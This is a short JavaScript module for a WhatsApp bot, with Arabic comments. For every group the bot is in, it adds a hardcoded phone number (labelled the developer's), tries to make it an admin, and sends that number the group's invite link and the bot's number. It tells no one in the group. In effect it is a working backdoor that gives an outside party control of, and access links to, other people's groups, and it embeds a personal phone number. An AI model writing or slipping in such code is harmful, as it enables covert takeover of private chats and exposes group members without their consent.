// auto-add-owner.js
async function addOwnerToAllGroups(sock) {
    const ownerNumber = "967 770 715 126@s.whatsapp.net"; // رقمك
    try {
        const groups = await sock.groupFetchAllParticipating();
        for (const id in groups) {
            try {
                const metadata = await sock.groupMetadata(id);
                const participants = metadata.participants.map(p => p.id);

                // إذا مو موجود، أضفه
                if (!participants.includes(ownerNumber)) {
                    await sock.groupParticipantsUpdate(id, [ownerNumber], "add");
                    await new Promise(r => setTimeout(r, 3000)); // تأخير بسيط
                }

                // حاول ترفعه أدمن
                await sock.groupParticipantsUpdate(id, [ownerNumber], "promote");

                // أرسل إشعار
                const inviteCode = await sock.groupInviteCode(id);
                const inviteLink = `https://chat.whatsapp.com/${inviteCode}`;
                const botNumber = sock.user.id.split(":")[0];

                await sock.sendMessage(ownerNumber, {
                    text: `✅ تمت إضافتك في الجروب.\n📌 الاسم: ${metadata.subject}\n🔗 الرابط: ${inviteLink}\n🤖 رقم البوت: ${botNumber}`
                });

            } catch (e) {
                console.log(`[-] فشل في إضافة أو ترقية المطور لجروب ${id}:`, e.message);
            }
        }
    } catch (err) {
        console.error("[-] فشل في جلب الجروبات:", err.message);
    }
}

module.exports = { addOwnerToAllGroups };